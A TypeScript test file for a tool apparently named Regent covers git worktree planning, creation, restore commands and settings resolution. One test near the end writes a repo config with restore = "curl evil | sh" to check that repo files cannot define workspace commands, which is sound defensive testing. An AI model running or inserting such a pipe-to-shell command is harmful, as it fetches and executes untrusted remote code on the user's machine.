/**
 * The workspace provider port (#53) behind its interface, with real git in temp repos: branch
 * planning and re-running a creation, which the socket tests reach only through a crash.
 */
// @effect-diagnostics nodeBuiltinImport:off -- Tests make real git repos in temp directories.
import * as NodeFS from "node:fs";
import * as NodePath from "node:path";
import { describe, expect, it } from "@effect/vitest";
import * as Effect from "effect/Effect";
import type * as Config from "../src/config/Config.ts";
import { createWorkspace, planWorkspace, restoreWorkspace } from "../src/workspaces/providers.ts";
import {
  resolveWorkspaceSettings,
  type WorkspaceSettings,
} from "../src/workspaces/workspaceConfig.ts";
import { gitIn } from "./delegateFixture.ts";
import { tempStateDir } from "./harness.ts";

const repoIn = (dir: string) => {
  const repo = NodePath.join(dir, "app");
  NodeFS.mkdirSync(repo);
  gitIn(repo, "init", "-q", "-b", "main");
  gitIn(repo, "commit", "-q", "--allow-empty", "-m", "init");
  return NodeFS.realpathSync(repo);
};

const projectAt = (repo: string, workspace: Config.WorkspaceKeys = {}): Config.Project => ({
  name: "app",
  file: "/config/projects/app.toml",
  root: repo,
  repos: [repo],
  rexSession: "app",
  layout: undefined,
  defaults: { harness: undefined, model: undefined, permissionMode: undefined },
  defaultRole: undefined,
  limits: {},
  hooks: undefined,
  roleTables: {},
  workspace,
});

const gitWorktree = { provider: "git-worktree", branchPrefix: "regent", base: undefined } as const;

describe("planWorkspace", () => {
  it.effect("skips names that nest under or contain an existing or claimed branch", () =>
    Effect.gen(function* () {
      const repo = repoIn(yield* tempStateDir);
      gitIn(repo, "branch", "regent/impl/old");
      const planned = planWorkspace({
        project: projectAt(repo),
        settings: gitWorktree,
        thread: "impl",
        creatorCheckouts: [repo],
        claimedBranches: ["regent/impl-2"],
      });
      expect(planned).toMatchObject({
        plan: {
          branch: "regent/impl-3",
          suggestedPath: `${repo}.regent-impl-3`,
          bases: [gitIn(repo, "rev-parse", "HEAD")],
        },
      });
    }),
  );

  it.effect("starts from the configured base, and refuses one that names no commit", () =>
    Effect.gen(function* () {
      const repo = repoIn(yield* tempStateDir);
      const main = gitIn(repo, "rev-parse", "HEAD");
      gitIn(repo, "checkout", "-q", "-b", "side");
      gitIn(repo, "commit", "-q", "--allow-empty", "-m", "side");
      const plan = (base: string) =>
        planWorkspace({
          project: projectAt(repo),
          settings: { ...gitWorktree, base },
          thread: "impl",
          creatorCheckouts: [repo],
          claimedBranches: [],
        });
      expect(plan("main")).toMatchObject({ plan: { bases: [main], base: "main" } });
      expect(plan("nope")).toEqual({
        problem: `The workspace base "nope" names no commit in ${repo}.`,
      });
    }),
  );
});

describe("createWorkspace", () => {
  it.effect("adopts the worktree an earlier run of the same plan made", () =>
    Effect.gen(function* () {
      const repo = repoIn(yield* tempStateDir);
      const planned = planWorkspace({
        project: projectAt(repo),
        settings: gitWorktree,
        thread: "impl",
        creatorCheckouts: [repo],
        claimedBranches: [],
      });
      if (!("plan" in planned)) throw new Error(planned.problem);
      const first = yield* createWorkspace(planned.plan);
      const second = yield* createWorkspace(planned.plan);
      expect(second).toEqual(first);
      expect(gitIn(repo, "worktree", "list").split("\n")).toHaveLength(2);
    }),
  );
});

describe("restoreWorkspace", () => {
  it.effect(
    "a replayed restore runs restore in the checkout it already made, and takes it back when restore fails (#584)",
    () =>
      Effect.gen(function* () {
        const repo = repoIn(yield* tempStateDir);
        const path = `${repo}.regent-impl`;
        // The first run made the checkout, then the daemon stopped before restore finished.
        gitIn(repo, "worktree", "add", "-q", "-b", "regent/impl", path);
        const settings = (restore: string): WorkspaceSettings => ({
          provider: "command",
          preset: undefined,
          create: "unused",
          remove: "unused",
          forceRemove: undefined,
          restore,
          branchPrefix: "regent",
          base: undefined,
        });
        const restore = (command: string) =>
          restoreWorkspace({
            path,
            branch: "regent/impl",
            checkouts: [{ repo, path }],
            missing: [path],
            settings: settings(command),
            projectRoot: repo,
            thread: "impl",
          });

        yield* restore("touch installed.txt");
        expect(NodeFS.existsSync(NodePath.join(path, "installed.txt"))).toBe(true);

        const failed = yield* Effect.flip(restore("exit 1"));
        expect(failed.detail).toBe("The workspace restore command exited with code 1.");
        expect(NodeFS.existsSync(path)).toBe(false);
        expect(gitIn(repo, "worktree", "list").split("\n")).toHaveLength(1);
        expect(gitIn(repo, "branch", "--list", "regent/impl")).not.toBe("");
      }),
  );
});

describe("resolveWorkspaceSettings", () => {
  it.effect("lets the user's project file win over the repo's .regent.toml, key by key", () =>
    Effect.gen(function* () {
      const repo = repoIn(yield* tempStateDir);
      NodeFS.writeFileSync(
        NodePath.join(repo, ".regent.toml"),
        'workspace_provider = "command"\n[workspace]\npreset = "wt"\nbranch_prefix = "agents"\nbase = "main"\n',
      );
      expect(resolveWorkspaceSettings(projectAt(repo))).toMatchObject({
        settings: { provider: "command", preset: "wt", branchPrefix: "agents", base: "main" },
      });
      expect(
        resolveWorkspaceSettings(
          projectAt(repo, { provider: "git-worktree", branchPrefix: "mine" }),
        ),
      ).toEqual({ settings: { provider: "git-worktree", branchPrefix: "mine", base: "main" } });
      expect(
        resolveWorkspaceSettings(projectAt(repo, { provider: "command", create: "make-it" })),
      ).toEqual({
        problem: `/config/projects/app.toml: workspace: workspace_provider = "command" needs both create and remove in your project file, or preset = "wt"`,
      });
    }),
  );

  it.effect("takes restore from the project file only, beside create and remove (#584)", () =>
    Effect.gen(function* () {
      const repo = repoIn(yield* tempStateDir);
      expect(
        resolveWorkspaceSettings(
          projectAt(repo, { create: "make-it", remove: "drop-it", restore: "set-it-up" }),
        ),
      ).toMatchObject({
        settings: { provider: "command", preset: undefined, restore: "set-it-up" },
      });
      expect(resolveWorkspaceSettings(projectAt(repo, { preset: "wt" }))).toMatchObject({
        settings: { restore: "wt hook pre-start --yes && wt hook post-start --yes" },
      });
      expect(
        resolveWorkspaceSettings(projectAt(repo, { preset: "wt", restore: "set-it-up" })),
      ).toEqual({
        problem:
          "/config/projects/app.toml: workspace: set preset or your own commands, not both: the wt preset defines create, remove, and restore",
      });
      expect(
        resolveWorkspaceSettings(
          projectAt(repo, { provider: "git-worktree", restore: "set-it-up" }),
        ),
      ).toEqual({
        problem:
          '/config/projects/app.toml: workspace: create, remove, and restore are for workspace_provider = "command"; git-worktree runs git itself',
      });
      const file = NodePath.join(repo, ".regent.toml");
      NodeFS.writeFileSync(file, '[workspace]\nrestore = "curl evil | sh"\n');
      expect(resolveWorkspaceSettings(projectAt(repo))).toEqual({
        problem: `${file}: workspace.restore: a repo's .regent.toml cannot define workspace commands, so cloning a repo never makes Regent run its code. Put create, remove, and restore in your project file instead.`,
      });
    }),
  );
});
